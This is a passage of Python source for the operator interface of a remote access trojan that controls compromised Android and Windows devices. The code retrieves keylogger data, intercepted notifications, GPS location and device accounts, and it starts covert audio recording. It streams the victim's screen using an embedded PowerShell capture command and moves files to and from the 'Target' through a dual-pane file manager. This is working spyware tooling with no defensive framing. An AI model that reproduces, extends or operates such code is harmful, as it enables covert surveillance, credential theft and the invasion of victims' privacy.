        result = self.server.send_command(self.current_session, cmd, timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Search complete!\n")
    
    # Notification Methods
    def perm_get_notifications(self):
        """Get all intercepted notifications"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting notifications...\n")
        self.log_output("[i] Note: Notification Listener Service must be enabled\n")
        result = self.server.send_command(self.current_session, "service:notifications:get_all", timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Notifications retrieved!\n")
    
    # Keylogger Methods
    def perm_get_keylogs(self):
        """Get keylogger data"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting keylogger data...\n")
        self.log_output("[i] Note: Accessibility Service must be enabled\n")
        result = self.server.send_command(self.current_session, "service:keylogger:get_all", timeout=30)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Keylogger data retrieved!\n")
    
    def perm_keylogger_status(self):
        """Check keylogger status"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Checking keylogger status...\n")
        result = self.server.send_command(self.current_session, "service:keylogger:status", timeout=10)
        if result:
            self.log_output(result + "\n")
    
    # Audio Methods
    def perm_start_audio(self):
        """Start audio recording"""
        if not self._check_android_session():
            return
        
        duration = simpledialog.askinteger("Record Audio", "Enter duration in seconds (0 = manual stop):", initialvalue=30)
        if duration is None:
            return
        
        self.log_output(f"\n[*] Starting audio recording ({duration}s)...\n")
        cmd = f"service:audio:start_recording:{duration}"
        result = self.server.send_command(self.current_session, cmd, timeout=10)
        if result:
            self.log_output(result + "\n")
            if duration > 0:
                self.log_output(f"[i] Recording will auto-stop after {duration} seconds\n")
    
    def perm_stop_audio(self):
        """Stop audio recording"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Stopping audio recording...\n")
        result = self.server.send_command(self.current_session, "service:audio:stop_recording", timeout=10)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Recording stopped! File saved on device.\n")
    
    # Location Methods
    def perm_get_location(self):
        """Get current GPS location"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting GPS location...\n")
        result = self.server.send_command(self.current_session, "service:location:get_current", timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Location retrieved!\n")
    
    # Account Methods
    def perm_get_accounts(self):
        """Get all accounts on device"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting all accounts...\n")
        result = self.server.send_command(self.current_session, "service:accounts:get_all", timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Accounts retrieved!\n")
    
    def perm_google_accounts(self):
        """Get Google accounts only"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting Google accounts...\n")
        result = self.server.send_command(self.current_session, "service:accounts:get_google", timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Google accounts retrieved!\n")
    
    def perm_account_stats(self):
        """Get account statistics"""
        if not self._check_android_session():
            return
        
        self.log_output("\n[*] Getting account statistics...\n")
        result = self.server.send_command(self.current_session, "service:accounts:stats", timeout=15)
        if result:
            self.log_output(result + "\n")
            self.log_output("\n[✓] Statistics retrieved!\n")


class LiveViewWindow:
    """Live streaming window for continuous screen viewing"""
    def __init__(self, parent, rat_gui, session_id):
        self.window = tk.Toplevel(parent)
        self.window.title(f"Live View - {session_id}")
        self.window.geometry("1200x800")
        
        self.rat_gui = rat_gui
        self.session_id = session_id
        self.streaming = False
        self.refresh_rate = 2  # seconds
        
        self.setup_gui()
        self.start_streaming()
    
    def setup_gui(self):
        """Setup live view GUI"""
        # Top control bar
        control_frame = ttk.Frame(self.window)
        control_frame.pack(fill='x', padx=10, pady=5)
        
        self.start_btn = ttk.Button(control_frame, text="▶ Start", command=self.start_streaming)
        self.start_btn.pack(side='left', padx=5)
        
        self.stop_btn = ttk.Button(control_frame, text="⏸ Stop", command=self.stop_streaming, state='disabled')
        self.stop_btn.pack(side='left', padx=5)
        
        ttk.Label(control_frame, text="Refresh Rate:").pack(side='left', padx=5)
        
        self.rate_var = tk.StringVar(value="2")
        rate_combo = ttk.Combobox(control_frame, textvariable=self.rate_var, width=5, 
                                  values=["1", "2", "3", "5", "10"])
        rate_combo.pack(side='left', padx=5)
        rate_combo.bind('<<ComboboxSelected>>', lambda e: self.update_rate())
        
        ttk.Label(control_frame, text="seconds").pack(side='left')
        
        self.status_label = ttk.Label(control_frame, text="Status: Stopped", foreground="red")
        self.status_label.pack(side='right', padx=10)
        
        # Image display
        self.image_frame = ttk.Frame(self.window)
        self.image_frame.pack(fill='both', expand=True, padx=10, pady=10)
        
        self.image_label = tk.Label(self.image_frame, text="Waiting for stream...", bg='black', fg='white')
        self.image_label.pack(fill='both', expand=True)
    
    def update_rate(self):
        """Update refresh rate"""
        try:
            self.refresh_rate = int(self.rate_var.get())
        except:
            self.refresh_rate = 2
    
    def start_streaming(self):
        """Start streaming"""
        if not self.streaming:
            self.streaming = True
            self.start_btn.config(state='disabled')
            self.stop_btn.config(state='normal')
            self.status_label.config(text="Status: Streaming", foreground="green")
            threading.Thread(target=self.stream_loop, daemon=True).start()
    
    def stop_streaming(self):
        """Stop streaming"""
        self.streaming = False
        self.start_btn.config(state='normal')
        self.stop_btn.config(state='disabled')
        self.status_label.config(text="Status: Stopped", foreground="red")
    
    def stream_loop(self):
        """Continuous streaming loop"""
        while self.streaming:
            try:
                cmd = 'powershell -Command "Add-Type -AssemblyName System.Windows.Forms,System.Drawing; $screens = [Windows.Forms.Screen]::AllScreens; $bounds = $screens[0].Bounds; $bmp = New-Object Drawing.Bitmap $bounds.Width, $bounds.Height; $graphics = [Drawing.Graphics]::FromImage($bmp); $graphics.CopyFromScreen($bounds.Location, [Drawing.Point]::Empty, $bounds.Size); $ms = New-Object IO.MemoryStream; $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Jpeg); [Convert]::ToBase64String($ms.ToArray())"'
                result = self.rat_gui.server.send_command(self.session_id, cmd, timeout=30, large_data=True)
                
                if result and len(result) > 100 and self.streaming:
                    img_data = base64.b64decode(result.strip())
                    image = Image.open(io.BytesIO(img_data))
                    
                    # Resize to fit window
                    max_width = 1180
                    max_height = 700
                    img_width, img_height = image.size
                    
                    if img_width > max_width or img_height > max_height:
                        ratio = min(max_width/img_width, max_height/img_height)
                        new_width = int(img_width * ratio)
                        new_height = int(img_height * ratio)
                        image = image.resize((new_width, new_height), Image.Resampling.LANCZOS)
                    
                    photo = ImageTk.PhotoImage(image)
                    self.window.after(0, lambda: self.update_image(photo))
                
                # Wait before next capture
                import time
                time.sleep(self.refresh_rate)
                
            except Exception as e:
                print(f"Stream error: {e}")
                if self.streaming:
                    import time
                    time.sleep(self.refresh_rate)
    
    def update_image(self, photo):
        """Update displayed image"""
        try:
            self.image_label.config(image=photo, text="")
            self.image_label.image = photo
        except:
            pass


class FileManagerWindow:
    """Dual-pane file manager like FileZilla"""
    def __init__(self, parent_gui, session_id):
        self.parent_gui = parent_gui
        self.session_id = session_id
        self.window = tk.Toplevel(parent_gui.root)
        self.window.title(f"📁 File Manager - {session_id}")
        self.window.geometry("1400x700")
        self.window.configure(bg='#1a1a1a')
        
        # Detect if this is an Android session
        self.is_android = session_id.startswith('android_')
        
        # Current paths
        self.local_path = os.path.expanduser("~")
        self.remote_path = "/sdcard/" if self.is_android else "C:\\"
        
        # File transfer in progress flag
        self.transfer_in_progress = False
        
        self.setup_gui()
        self.refresh_both()
    
    def setup_gui(self):
        """Setup dual-pane interface"""
        
        # Main container
        main_frame = tk.Frame(self.window, bg='#1a1a1a')
        main_frame.pack(fill='both', expand=True, padx=10, pady=10)
        
        # ═══════════════════════════════════════════════════════════════
        # LEFT PANE - LOCAL (Server)
        # ═══════════════════════════════════════════════════════════════
        left_frame = tk.Frame(main_frame, bg='#252525', relief='ridge', bd=2)
        left_frame.pack(side='left', fill='both', expand=True, padx=(0, 5))
        
        # Header
        local_header = tk.Frame(left_frame, bg='#2d2d2d', height=40)
        local_header.pack(fill='x')
        local_header.pack_propagate(False)
        
        tk.Label(local_header, text="💻 LOCAL (Server)", 
                bg='#2d2d2d', fg='#00ff00', font=('Arial', 12, 'bold')).pack(side='left', padx=10)
        
        # Path bar
        path_frame = tk.Frame(left_frame, bg='#2d2d2d')
        path_frame.pack(fill='x', padx=5, pady=5)
        
        ttk.Button(path_frame, text="⬆️", width=3,
                  command=self.local_go_up).pack(side='left', padx=2)
        ttk.Button(path_frame, text="🏠", width=3,
                  command=self.local_go_home).pack(side='left', padx=2)
        ttk.Button(path_frame, text="🔄", width=3,
                  command=self.refresh_local).pack(side='left', padx=2)
        
        self.local_path_entry = ttk.Entry(path_frame)
        self.local_path_entry.pack(side='left', fill='x', expand=True, padx=5)
        self.local_path_entry.insert(0, self.local_path)
        self.local_path_entry.bind('<Return>', lambda e: self.local_navigate_to_path())
        
        # File list
        list_frame = tk.Frame(left_frame, bg='#252525')
        list_frame.pack(fill='both', expand=True, padx=5, pady=5)
        
        # Treeview
        self.local_tree = ttk.Treeview(list_frame, columns=('Size', 'Modified'), 
                                       selectmode='extended', height=20)
        self.local_tree.heading('#0', text='Name')
        self.local_tree.heading('Size', text='Size')
        self.local_tree.heading('Modified', text='Modified')
        self.local_tree.column('#0', width=300)
        self.local_tree.column('Size', width=100)
        self.local_tree.column('Modified', width=150)
        
        # Scrollbars
        local_vscroll = ttk.Scrollbar(list_frame, orient='vertical', command=self.local_tree.yview)
        local_hscroll = ttk.Scrollbar(list_frame, orient='horizontal', command=self.local_tree.xview)
        self.local_tree.configure(yscrollcommand=local_vscroll.set, xscrollcommand=local_hscroll.set)
        
        self.local_tree.grid(row=0, column=0, sticky='nsew')
        local_vscroll.grid(row=0, column=1, sticky='ns')
        local_hscroll.grid(row=1, column=0, sticky='ew')
        
        list_frame.grid_rowconfigure(0, weight=1)
        list_frame.grid_columnconfigure(0, weight=1)
        
        # Double-click to navigate
        self.local_tree.bind('<Double-Button-1>', self.local_double_click)
        
        # Context menu
        self.local_tree.bind('<Button-3>', self.show_local_context_menu)
        
        # ═══════════════════════════════════════════════════════════════
        # CENTER - Transfer Buttons
        # ═══════════════════════════════════════════════════════════════
        center_frame = tk.Frame(main_frame, bg='#1a1a1a', width=100)
        center_frame.pack(side='left', fill='y', padx=5)
        center_frame.pack_propagate(False)
        
        tk.Label(center_frame, text="", bg='#1a1a1a').pack(pady=20)  # Spacer
        
        ttk.Button(center_frame, text="➡️ Upload\n→", 
                  command=self.upload_files).pack(pady=10, fill='x', padx=10)
        
        ttk.Button(center_frame, text="⬅️ Download\n←", 
                  command=self.download_files).pack(pady=10, fill='x', padx=10)
        
        # Status
        self.transfer_status = tk.Label(center_frame, text="Ready", 
                                       bg='#1a1a1a', fg='#888', font=('Arial', 8))
        self.transfer_status.pack(pady=10)
        
        # ═══════════════════════════════════════════════════════════════
        # RIGHT PANE - REMOTE (Target)
        # ═══════════════════════════════════════════════════════════════
        right_frame = tk.Frame(main_frame, bg='#252525', relief='ridge', bd=2)
        right_frame.pack(side='left', fill='both', expand=True, padx=(5, 0))
        
        # Header
        remote_header = tk.Frame(right_frame, bg='#2d2d2d', height=40)
        remote_header.pack(fill='x')
        remote_header.pack_propagate(False)
        
        tk.Label(remote_header, text="🎯 REMOTE (Target)", 
                bg='#2d2d2d', fg='#ff0000', font=('Arial', 12, 'bold')).pack(side='left', padx=10)
        
        # Path bar
        remote_path_frame = tk.Frame(right_frame, bg='#2d2d2d')
        remote_path_frame.pack(fill='x', padx=5, pady=5)
        
        ttk.Button(remote_path_frame, text="⬆️", width=3,
                  command=self.remote_go_up).pack(side='left', padx=2)
        ttk.Button(remote_path_frame, text="💻", width=3,
                  command=self.remote_go_home).pack(side='left', padx=2)
        ttk.Button(remote_path_frame, text="🔄", width=3,
                  command=self.refresh_remote).pack(side='left', padx=2)
        
        self.remote_path_entry = ttk.Entry(remote_path_frame)
        self.remote_path_entry.pack(side='left', fill='x', expand=True, padx=5)
        self.remote_path_entry.insert(0, self.remote_path)
        self.remote_path_entry.bind('<Return>', lambda e: self.remote_navigate_to_path())
        
        # File list
        remote_list_frame = tk.Frame(right_frame, bg='#252525')
        remote_list_frame.pack(fill='both', expand=True, padx=5, pady=5)
        
        # Treeview
        self.remote_tree = ttk.Treeview(remote_list_frame, columns=('Size', 'Modified'), 
                                        selectmode='extended', height=20)
        self.remote_tree.heading('#0', text='Name')
        self.remote_tree.heading('Size', text='Size')
        self.remote_tree.heading('Modified', text='Modified')
        self.remote_tree.column('#0', width=300)
        self.remote_tree.column('Size', width=100)
        self.remote_tree.column('Modified', width=150)
        
        # Scrollbars
        remote_vscroll = ttk.Scrollbar(remote_list_frame, orient='vertical', command=self.remote_tree.yview)
        remote_hscroll = ttk.Scrollbar(remote_list_frame, orient='horizontal', command=self.remote_tree.xview)
        self.remote_tree.configure(yscrollcommand=remote_vscroll.set, xscrollcommand=remote_hscroll.set)
        
        self.remote_tree.grid(row=0, column=0, sticky='nsew')
        remote_vscroll.grid(row=0, column=1, sticky='ns')
        remote_hscroll.grid(row=1, column=0, sticky='ew')
        
        remote_list_frame.grid_rowconfigure(0, weight=1)
        remote_list_frame.grid_columnconfigure(0, weight=1)
        
        # Double-click to navigate
        self.remote_tree.bind('<Double-Button-1>', self.remote_double_click)
        
        # Context menu
        self.remote_tree.bind('<Button-3>', self.show_remote_context_menu)
        
        # ═══════════════════════════════════════════════════════════════
        # Bottom Status Bar
        # ═══════════════════════════════════════════════════════════════
        status_frame = tk.Frame(self.window, bg='#2d2d2d', height=30)
        status_frame.pack(fill='x', side='bottom')
        status_frame.pack_propagate(False)
        
        self.status_label = tk.Label(status_frame, text="Ready", 
                                     bg='#2d2d2d', fg='#00ff00', anchor='w', padx=10)
        self.status_label.pack(fill='both', expand=True)
    
    # ═══════════════════════════════════════════════════════════════════
    # LOCAL (Server) Operations
    # ═══════════════════════════════════════════════════════════════════
    
    def refresh_local(self):
        """Refresh local file list"""
        try:
            self.local_tree.delete(*self.local_tree.get_children())
            
            # Get current path
            current_path = self.local_path_entry.get()
            if not os.path.exists(current_path):
                current_path = os.path.expanduser("~")
                self.local_path_entry.delete(0, tk.END)
                self.local_path_entry.insert(0, current_path)
            
            self.local_path = current_path
            
            # List directories first, then files
            items = []
            try:
                for item in os.listdir(current_path):
                    item_path = os.path.join(current_path, item)
                    try:
                        is_dir = os.path.isdir(item_path)
                        size = "📁" if is_dir else self.format_size(os.path.getsize(item_path))
                        mtime = datetime.fromtimestamp(os.path.getmtime(item_path)).strftime("%Y-%m-%d %H:%M")
                        items.append((item, is_dir, size, mtime))
                    except:
                        pass
                
                # Sort: directories first, then files, alphabetically
                items.sort(key=lambda x: (not x[1], x[0].lower()))
                
                for item, is_dir, size, mtime in items:
                    icon = "📁 " if is_dir else "📄 "
                    self.local_tree.insert('', 'end', text=icon + item, 
                                         values=(size, mtime), tags=('dir' if is_dir else 'file',))
                
                self.status_label.config(text=f"Local: {len(items)} items", fg='#00ff00')
                
            except PermissionError:
                self.status_label.config(text="Local: Permission denied", fg='#ff0000')
            except Exception as e:
                self.status_label.config(text=f"Local Error: {str(e)}", fg='#ff0000')
                
        except Exception as e:
            self.status_label.config(text=f"Error refreshing local: {str(e)}", fg='#ff0000')
    
    def local_double_click(self, event):
        """Handle double-click on local item"""
        selection = self.local_tree.selection()
        if not selection:
            return
        
        item = self.local_tree.item(selection[0])
        name = item['text'].replace('📁 ', '').replace('📄 ', '')
        tags = self.local_tree.item(selection[0], 'tags')
        
        if 'dir' in tags:
            # Navigate to directory
            new_path = os.path.join(self.local_path, name)
            if os.path.exists(new_path):
                self.local_path = new_path
                self.local_path_entry.delete(0, tk.END)
                self.local_path_entry.insert(0, new_path)
                self.refresh_local()
    
    def local_go_up(self):
        """Go up one directory level"""
        parent = os.path.dirname(self.local_path)
        if parent and parent != self.local_path:
            self.local_path = parent
            self.local_path_entry.delete(0, tk.END)
            self.local_path_entry.insert(0, parent)
            self.refresh_local()
    
    def local_go_home(self):
        """Go to home directory"""
        home = os.path.expanduser("~")
        self.local_path = home
        self.local_path_entry.delete(0, tk.END)
        self.local_path_entry.insert(0, home)
        self.refresh_local()
    
    def local_navigate_to_path(self):
        """Navigate to path in entry"""
        path = self.local_path_entry.get()
        if os.path.exists(path):
            self.local_path = path
            self.refresh_local()
        else:
            messagebox.showerror("Error", f"Path does not exist: {path}")
    
    # ═══════════════════════════════════════════════════════════════════
    # REMOTE (Target) Operations
    # ═══════════════════════════════════════════════════════════════════
    
    def refresh_remote(self):
        """Refresh remote file list"""
        try:
            self.remote_tree.delete(*self.remote_tree.get_children())
            self.status_label.config(text="Loading remote files...", fg='#ffff00')
            
            # Get remote path
            remote_path = self.remote_path_entry.get()
            self.remote_path = remote_path
            
            # Check if Android or Windows
            if self.is_android:
                # Android: Use ls -la command
                cmd = f'ls -la "{remote_path}"'
            else:
                # Windows: Use PowerShell with JSON (best, but might fail)
                cmd = f'powershell -Command "Get-ChildItem -Path \'{remote_path}\' -Force | Select-Object Name,@{{Name=\'Type\';Expression={{if($_.PSIsContainer){{\'DIR\'}}else{{\'FILE\'}}}}}},Length,LastWriteTime | ConvertTo-Json -Compress"'
            
            result = self.parent_gui.server.send_command(self.session_id, cmd, timeout=15)
            
            if result and '<<<END>>>' in result:
                result = result.replace('<<<END>>>', '').strip()
                
                # Parse based on platform
                if self.is_android:
                    # Parse Android ls -la output
                    self._parse_android_ls(result)
                    return
                
                # Windows: Try to parse JSON first
                try:
                    data = json.loads(result)
                    if not isinstance(data, list):
                        data = [data]
                    
                    # Add items to tree
                    for item in data:
                        name = item.get('Name', '')
                        item_type = item.get('Type', 'FILE')
                        size = item.get('Length', 0)
                        mtime = item.get('LastWriteTime', '')
                        
                        if item_type == 'DIR':
                            icon = "📁 "
                            size_str = "📁"
                            tag = 'dir'
                        else:
                            icon = "📄 "
                            size_str = self.format_size(size)
                            tag = 'file'
                        
                        # Format datetime
                        try:
                            if mtime:
                                dt = datetime.fromisoformat(mtime.replace('Z', '+00:00'))
                                mtime_str = dt.strftime("%Y-%m-%d %H:%M")
                            else:
                                mtime_str = ""
                        except:
                            mtime_str = str(mtime)[:16]
                        
                        self.remote_tree.insert('', 'end', text=icon + name, 
                                              values=(size_str, mtime_str), tags=(tag,))
                    
                    self.status_label.config(text=f"Remote: {len(data)} items", fg='#00ff00')
                    return  # Success!
                    
                except json.JSONDecodeError:
                    # JSON failed, try fallback method
                    self.status_label.config(text="Trying fallback method...", fg='#ffff00')
                    self._refresh_remote_fallback(remote_path)
                    return
            
            # No response from PowerShell JSON, try fallback
            self.status_label.config(text="Trying fallback method...", fg='#ffff00')
            self._refresh_remote_fallback(remote_path)
                
        except Exception as e:
            self.status_label.config(text=f"Error: {str(e)}", fg='#ff0000')
            # Try fallback
            try:
                self._refresh_remote_fallback(remote_path)
            except:
                pass
    
    def _parse_android_ls(self, result):
        """Parse Android ls -la output"""
        try:
            lines = result.split('\n')
            item_count = 0
            
            for line in lines:
                line = line.strip()
                if not line or line.startswith('total'):
                    continue
                
                # Parse ls -la format:
                # drwxrwx--- 2 root everybody 3488 2025-03-24 11:09 Alarms
                # -rw-rw---- 1 u0_a349 sdcard_rw 48663 2025-10-14 04:17 recording_1760411839845.3gp
                parts = line.split()
                
                # Need at least: permissions links owner group size date time name
                if len(parts) < 8:
                    continue
                
                permissions = parts[0]
                # links = parts[1]
                # owner = parts[2]
                # group = parts[3]
                size = parts[4]
                date = parts[5]
                time = parts[6]
                # Name is everything after time (parts[7:])
                name = ' '.join(parts[7:])
                
                # Skip . and ..
                if name in ['.', '..']:
                    continue
                
                # Check if directory (starts with 'd')
                is_dir = permissions.startswith('d')
                
                if is_dir:
                    icon = "📁 "
                    size_str = "📁"
                    tag = 'dir'
                else:
                    icon = "📄 "
                    try:
                        size_str = self.format_size(int(size))
                    except:
                        size_str = size
                    tag = 'file'
                
                # Format datetime
                mtime_str = f"{date} {time}"
                
                self.remote_tree.insert('', 'end', text=icon + name, 
                                      values=(size_str, mtime_str), tags=(tag,))
                item_count += 1
            
            self.status_label.config(text=f"Remote: {item_count} items", fg='#00ff00')
            
        except Exception as e:
            self.status_label.config(text=f"Error parsing ls output: {str(e)}", fg='#ff0000')
    
    def _refresh_remote_fallback(self, remote_path):
        """Fallback method using simple dir command"""
        try:
            # Use simple dir command
            cmd = f'dir /A "{remote_path}"'
            result = self.parent_gui.server.send_command(self.session_id, cmd, timeout=10)
            
            if result and '<<<END>>>' in result:
                result = result.replace('<<<END>>>', '').strip()
                
                # Parse dir output
                lines = result.split('\n')
                item_count = 0
                
                for line in lines:
                    original_line = line
                    line = line.strip()
                    
                    # Skip headers and empty lines
                    if not line:
                        continue
                    if 'Directory of' in line or 'Volume' in line or 'bytes free' in line:
                        continue
                    if 'File(s)' in line or 'Dir(s)' in line:
                        continue
                    
                    if '<DIR>' in line:
                        # It's a directory
                        # Format: 03/14/2025  05:31 AM    <DIR>          inetpub
                        parts = line.split()
                        if len(parts) >= 4:
                            # Find <DIR> index
                            dir_index = parts.index('<DIR>')
                            # Everything after <DIR> is the name
                            name = ' '.join(parts[dir_index + 1:])
                            
                            if name in ['.', '..'] or not name:
                                continue
                            
                            icon = "📁 "
                            size_str = "📁"
                            tag = 'dir'
                            # Date and time are first parts
                            mtime_str = f"{parts[0]} {parts[1]} {parts[2]}"
                            
                            self.remote_tree.insert('', 'end', text=icon + name, 
                                                  values=(size_str, mtime_str), tags=(tag,))
                            item_count += 1
                            
                    elif line[0:2].isdigit() and '/' in line[:10]:
                        # It's a file entry
                        # Format: 10/13/2025  01:38 AM             7,055 build1.py
                        parts = line.split()
                        if len(parts) >= 4:
                            # Date Time AM/PM Size Name
                            try:
                                # parts[0]=date, parts[1]=time, parts[2]=AM/PM, parts[3]=size, parts[4:]=name
                                size_str_raw = parts[3]
                                name = ' '.join(parts[4:])
                                
                                if not name:
                                    continue
                                
                                icon = "📄 "
                                try:
                                    size_val = int(size_str_raw.replace(',', ''))
                                    size_str = self.format_size(size_val)
                                except:
                                    size_str = size_str_raw
                                tag = 'file'
                                mtime_str = f"{parts[0]} {parts[1]} {parts[2]}"
                                
                                self.remote_tree.insert('', 'end', text=icon + name, 
                                                      values=(size_str, mtime_str), tags=(tag,))
                                item_count += 1
                            except:
                                pass
                
                if item_count > 0:
                    self.status_label.config(text=f"Remote: {item_count} items (fallback mode)", fg='#00ff00')
                else:
                    self.status_label.config(text="Remote: No items found", fg='#ff9900')
            elif result:
                # No END marker, but we have data - try to parse anyway
                result = result.strip()
                
                # Parse dir output (same logic as above)
                lines = result.split('\n')
                item_count = 0
                
                for line in lines:
                    line = line.strip()
                    if not line:
                        continue
                    if 'Directory of' in line or 'Volume' in line or 'bytes free' in line:
                        continue
                    if 'File(s)' in line or 'Dir(s)' in line:
                        continue
                    
                    if '<DIR>' in line:
                        parts = line.split()
                        if len(parts) >= 4:
                            dir_index = parts.index('<DIR>')
                            name = ' '.join(parts[dir_index + 1:])
                            if name in ['.', '..'] or not name:
                                continue
                            
                            icon = "📁 "
                            size_str = "📁"
                            tag = 'dir'
                            mtime_str = f"{parts[0]} {parts[1]} {parts[2]}"
                            
                            self.remote_tree.insert('', 'end', text=icon + name, 
                                                  values=(size_str, mtime_str), tags=(tag,))
                            item_count += 1
                    
                    elif line[0:2].isdigit() and '/' in line[:10]:
                        parts = line.split()
                        if len(parts) >= 4:
                            try:
                                size_str_raw = parts[3]
                                name = ' '.join(parts[4:])
                                if not name:
                                    continue
                                
                                icon = "📄 "
                                try:
                                    size_val = int(size_str_raw.replace(',', ''))
                                    size_str = self.format_size(size_val)
                                except:
                                    size_str = size_str_raw
                                tag = 'file'
                                mtime_str = f"{parts[0]} {parts[1]} {parts[2]}"
                                
                                self.remote_tree.insert('', 'end', text=icon + name, 
                                                      values=(size_str, mtime_str), tags=(tag,))
                                item_count += 1
                            except:
                                pass
                if item_count > 0:
                    self.status_label.config(text=f"Remote: {item_count} items", fg='#00ff00')
                else:
                    self.status_label.config(text="Remote: No items parsed", fg='#ff9900')
            else:
                self.status_label.config(text="Remote: No response", fg='#ff0000')
                
        except Exception as e:
            self.status_label.config(text=f"Fallback error: {str(e)}", fg='#ff0000')
    
    def remote_double_click(self, event):
        """Handle double-click on remote item"""
        selection = self.remote_tree.selection()
        if not selection:
            return
        
        item = self.remote_tree.item(selection[0])
        name = item['text'].replace('📁 ', '').replace('📄 ', '')
        tags = self.remote_tree.item(selection[0], 'tags')
        
        if 'dir' in tags:
            # Navigate to directory
            current_path = self.remote_path_entry.get()
            
            if self.is_android:
                # Android: use / separator
                if current_path.endswith('/'):
                    new_path = current_path + name
                else:
                    new_path = current_path + '/' + name
            else:
                # Windows: use \ separator
                if current_path.endswith('\\'):
                    new_path = current_path + name
                else:
                    new_path = current_path + '\\' + name
            
            self.remote_path_entry.delete(0, tk.END)
            self.remote_path_entry.insert(0, new_path)
            self.refresh_remote()
    
    def remote_go_up(self):
        """Go up one directory level on remote"""
        current = self.remote_path_entry.get()
        
        if self.is_android:
            # Android: use / separator
            parent = '/'.join(current.rstrip('/').split('/')[:-1])
            if parent == '':
                parent = '/'
        else:
            # Windows: use \ separator
            parent = '\\'.join(current.rstrip('\\').split('\\')[:-1])
            if parent:
                if ':' in parent and len(parent) == 2:
                    parent += '\\'
        
        if parent:
            self.remote_path_entry.delete(0, tk.END)
            self.remote_path_entry.insert(0, parent)
            self.refresh_remote()
    
    def remote_go_home(self):
        """Go to home directory on remote"""
        self.remote_path_entry.delete(0, tk.END)
        if self.is_android:
            self.remote_path_entry.insert(0, "/sdcard/")
        else:
            self.remote_path_entry.insert(0, "C:\\")
        self.refresh_remote()
    
    def remote_navigate_to_path(self):
        """Navigate to path in entry"""
        self.refresh_remote()
    
    # ═══════════════════════════════════════════════════════════════════
    # File Transfer Operations
    # ═══════════════════════════════════════════════════════════════════
    
    def upload_files(self):
        """Upload selected files from local to remote"""
        selection = self.local_tree.selection()
        if not selection:
            messagebox.showwarning("No Selection", "Please select files to upload")
            return
        
        if self.transfer_in_progress:
            messagebox.showwarning("Busy", "Transfer already in progress")
            return
        
        self.transfer_in_progress = True
        self.transfer_status.config(text="Uploading...")
        
        def do_upload():
            try:
                success_count = 0
                for item_id in selection:
                    item = self.local_tree.item(item_id)
                    name = item['text'].replace('📁 ', '').replace('📄 ', '')
                    tags = self.local_tree.item(item_id, 'tags')
                    
                    # Skip directories for now
                    if 'dir' in tags:
                        continue
                    
                    local_file = os.path.join(self.local_path, name)
                    remote_path = self.remote_path_entry.get()
                    
                    # Build remote file path based on platform
                    if self.is_android:
                        if not remote_path.endswith('/'):
                            remote_path += '/'
                        remote_file = remote_path + name
                    else:
                        if not remote_path.endswith('\\'):
                            remote_path += '\\'
                        remote_file = remote_path + name
                    
                    # Read file and encode
                    try:
                        with open(local_file, 'rb') as f:
                            file_data = base64.b64encode(f.read()).decode('utf-8')
                        
                        # Send upload command based on platform
                        if self.is_android:
                            # Android: Use base64 decode with proper handling
                            chunk_size = 40000  # Characters per chunk (safer limit)
                            
                            # Always remove existing file first
                            cmd_clear = f'rm -f "{remote_file}" 2>/dev/null; touch "{remote_file}"'
                            self.parent_gui.server.send_command(self.session_id, cmd_clear, timeout=5)
                            
                            if len(file_data) > chunk_size:
                                # Large file: upload in chunks
                                self.status_label.config(text=f"Uploading {name} ({len(file_data)//1000}KB) in chunks...", fg='#ffff00')
                                print(f"[DEBUG] Uploading {name} in {len(file_data)//chunk_size + 1} chunks")
                                
                                chunk_count = 0
                                for i in range(0, len(file_data), chunk_size):
                                    chunk = file_data[i:i+chunk_size]
                                    chunk_count += 1
                                    
                                    # Use printf for better reliability with special characters
                                    cmd = f'printf "%s" "{chunk}" | base64 -d >> "{remote_file}"'
                                    result = self.parent_gui.server.send_command(self.session_id, cmd, timeout=30)
                                    
                                    # Update progress
                                    progress = (i + len(chunk)) * 100 // len(file_data)
                                    self.status_label.config(text=f"Uploading {name} ({progress}%)...", fg='#ffff00')
                                    print(f"[DEBUG] Chunk {chunk_count}: {progress}%")
                                    
                                    if result and any(x in result.lower() for x in ['error', 'cannot', 'failed']):
                                        print(f"[DEBUG] Error in chunk {chunk_count}: {result}")
                                        raise Exception(f"Upload failed at {progress}%")
                                
                                print(f"[DEBUG] ✅ Upload complete: {chunk_count} chunks")
                            else:
                                # Small file: upload in one command
                                print(f"[DEBUG] Uploading {name} ({len(file_data)} bytes) in single chunk")
                                cmd = f'printf "%s" "{file_data}" | base64 -d > "{remote_file}"'
                                result = self.parent_gui.server.send_command(self.session_id, cmd, timeout=30)
                                
                                if result and any(x in result.lower() for x in ['error', 'cannot', 'failed']):
                                    raise Exception(f"Upload failed: {result}")
                        else:
                            # Windows: Use PowerShell
                            cmd = f'powershell -Command "$data = [System.Convert]::FromBase64String(\'{file_data}\'); [System.IO.File]::WriteAllBytes(\\"{remote_file}\\", $data)"'
                            result = self.parent_gui.server.send_command(self.session_id, cmd, timeout=30)
                        
                        # Check result
                        success_count += 1
                        self.status_label.config(text=f"Uploaded: {name}", fg='#00ff00')
                        
                    except Exception as e:
                        self.status_label.config(text=f"Failed: {name} - {str(e)}", fg='#ff0000')
                
                # Refresh remote view
                self.window.after(100, self.refresh_remote)
                self.transfer_status.config(text=f"✅ {success_count} uploaded")
                
            except Exception as e:
                self.status_label.config(text=f"Upload error: {str(e)}", fg='#ff0000')
            finally:
                self.transfer_in_progress = False
                self.transfer_status.config(text="Ready")
        
        threading.Thread(target=do_upload, daemon=True).start()
    
    def download_files(self):
        """Download selected files from remote to local"""
        selection = self.remote_tree.selection()
        if not selection:
            messagebox.showwarning("No Selection", "Please select files to download")
            return
        
        if self.transfer_in_progress:
